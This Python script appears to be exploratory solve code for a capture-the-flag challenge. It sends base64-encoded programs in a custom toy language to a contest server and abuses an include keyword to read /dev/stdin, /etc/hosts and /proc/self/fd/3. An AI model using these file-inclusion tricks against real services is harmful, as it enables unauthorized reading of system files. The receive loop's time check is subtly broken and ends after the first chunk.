import socket, base64, time

def run_remote(prog, extra=b"", shutdown_write=False, timeout=10):
    payload = prog.encode()
    data = base64.b64encode(payload).decode()
    s = socket.create_connection(("tcp.sasc.tf", 31337), timeout=8)
    s.sendall(data.encode() + b"\n")
    time.sleep(0.2)
    if extra:
        s.sendall(extra)
    if shutdown_write:
        s.shutdown(socket.SHUT_WR)
    s.settimeout(timeout)
    buf = b""
    try:
        while True:
            chunk = s.recv(4096)
            if not chunk: break
            buf += chunk
            if time.time() > 10: break
    except socket.timeout:
        pass
    s.close()
    return buf

# 1. stdin-forage with EOF: extra data = a second program (valid babuin line 1: 'output' is NOT top-level -> parse error expected)
r1 = run_remote('forage "/dev/stdin"\nbabuin main()\n\toutput("hi")\n\thoard 0\n',
                extra=b'output("pwned")\n', shutdown_write=True)
print("fd0-forage+EOF  :", r1[:200])

# 2. same but extra data IS valid second-stage at top level (forage another file)
r2 = run_remote('forage "/dev/stdin"\nbabuin main()\n\toutput("hi")\n\thoard 0\n',
                extra=b'forage "/etc/hosts"\nbabuin md()\n\treturn 1\n', shutdown_write=True)
print("fd0-stage2      :", r2[:200])

# 3. /proc/self/fd/3 as second-stage (via stdin) to prove fd3=main-file without cycle
r3 = run_remote('forage "/dev/stdin"\nbabuin main()\n\toutput("hi")\n\thoard 0\n',
                extra=b'forage "/proc/self/fd/3"\n', shutdown_write=True)
print("fd3-via-stdin   :", r3[:200])

time.sleep(1)
